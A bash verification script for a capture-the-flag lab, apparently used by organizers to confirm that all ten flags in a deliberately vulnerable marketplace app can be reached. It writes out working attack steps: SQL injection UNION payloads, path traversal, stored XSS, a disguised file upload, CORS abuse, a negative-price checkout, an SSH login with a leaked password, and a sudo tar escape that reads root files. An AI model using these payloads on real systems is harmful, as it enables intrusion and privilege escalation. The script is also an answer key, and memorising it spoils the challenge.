#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2211
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
SVC_PASSWORD="Pivot2022!"
ADMIN_TOKEN="marketplace-admin-review-7e1c"
SELLER_TOKEN="seller-mara-boutique-sess-4b2a"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'palimpsest-master-marketplacepivot:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flag 1: info disclosure (archive draft) chained straight into IDOR (/api/account/2) =="
HINT=$(SSH "curl -s http://localhost:5000/archive/pivot_notes_draft.txt")
echo "$HINT" | grep -q "account id 2" || { echo "info-disclosure hint missing expected content" >&2; exit 1; }
F1=$(SSH "curl -s http://localhost:5000/api/account/2" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 1 "$F1"

echo "== Flag 2: SQLi UNION leak of a seller export path, then path traversal download =="
ENCODED_PAYLOAD=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"zzz' UNION SELECT 999, path, path FROM seller_exports WHERE id=501-- \"))")
LEAKED_PATH=$(SSH "curl -s 'http://localhost:5000/search-listings?q=$ENCODED_PAYLOAD'" | grep -oE '#999 -- [^<]+' | sed 's/#999 -- //')
ENCODED_FILE=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$LEAKED_PATH")
F2=$(SSH "curl -s 'http://localhost:5000/download?file=$ENCODED_FILE'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"

echo "== Flag 3: stored XSS -> CSRF/clickjacking-gated admin action -> bot exfil (one chain) =="
SSH "curl -s -X POST http://localhost:5000/product/1/review --data-urlencode 'author=attacker' --data-urlencode 'body=<script>document.getElementById(\"exfil-slot\").textContent = document.getElementById(\"admin-secret\").textContent;</script>'" >/dev/null
HEADERS3=$(SSH "curl -sI 'http://localhost:5000/admin/verify-seller' --cookie 'admin_token=$ADMIN_TOKEN'")
if echo "$HEADERS3" | grep -qi 'x-frame-options\|content-security-policy'; then
    echo "Anti-framing header present on /admin/verify-seller -- box is not vulnerable as designed!" >&2
    exit 1
fi
SSH "curl -s 'http://localhost:5000/admin/verify-seller?seller_id=1' --cookie 'admin_token=$ADMIN_TOKEN'" >/dev/null
SSH "curl -s -X POST http://localhost:5000/admin/run-review-bot --cookie 'admin_token=$ADMIN_TOKEN' --data 'product_id=1'" >/dev/null
sleep 2
F3=$(SSH "curl -s http://localhost:5000/admin/bot-result --cookie 'admin_token=$ADMIN_TOKEN'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 3 "$F3"

echo "== Flag 4: file upload -- disguised .html accepted as 'image/png', served back verbatim =="
SSH "printf '<html><body>disguised upload</body></html>' > /tmp/evil.html && curl -s -F 'image=@/tmp/evil.html;type=image/png' http://localhost:5000/seller/1/upload-image" >/dev/null
F4=$(SSH "curl -s http://localhost:5000/uploads/seller_1_evil.html" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 4 "$F4"

echo "== Flag 5: CORS misconfiguration -- reflected Origin + Access-Control-Allow-Credentials: true =="
CORS_HEADERS=$(SSH "curl -s -D - -o /dev/null -H 'Origin: https://evil-flag5.example' --cookie 'seller_token=$SELLER_TOKEN' http://localhost:5000/api/seller/dashboard")
echo "$CORS_HEADERS" | grep -qi 'access-control-allow-origin: https://evil-flag5.example' || { echo "Origin not reflected -- CORS bug not present as designed!" >&2; exit 1; }
echo "$CORS_HEADERS" | grep -qi 'access-control-allow-credentials: true' || { echo "Credentials not allowed -- CORS bug not present as designed!" >&2; exit 1; }
F5=$(SSH "curl -s -H 'Origin: https://evil-flag5.example' --cookie 'seller_token=$SELLER_TOKEN' http://localhost:5000/api/seller/dashboard" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 5 "$F5"

echo "== Flag 6: business logic flaw -- client-trusted price/qty gives a negative order total =="
F6=$(SSH "curl -s -X POST http://localhost:5000/checkout -H 'Content-Type: application/json' -d '{\"items\":[{\"product_id\":3,\"price\":10,\"qty\":-5}]}'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 6 "$F6"

echo "== Flag 7-8: SSH foothold with the leaked 'pivot_svc' credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null pivot_svc@localhost cat user.txt")
check 7 "$F7"
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null pivot_svc@localhost cat notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"

echo "== Flag 9: root-only log, read via the 'tar' GTFOBins escape =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null pivot_svc@localhost 'sudo tar cf - /var/log/palimpsest_ops.log | tar xO'" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 9 "$F9"

echo "== Flag 10: root.txt via the same escape =="
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null pivot_svc@localhost 'sudo tar cf - /root/root.txt | tar xO'")
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
